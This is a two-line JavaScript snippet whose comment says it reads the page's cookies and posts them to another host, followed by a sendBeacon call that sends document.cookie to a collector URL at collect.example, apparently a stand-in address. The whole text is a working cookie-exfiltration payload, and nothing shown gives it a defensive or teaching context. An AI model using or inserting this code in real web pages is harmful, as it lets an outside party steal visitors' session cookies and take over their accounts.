// Reads the page's cookies and posts them to another host.
navigator.sendBeacon('https://collect.example/c', document.cookie);
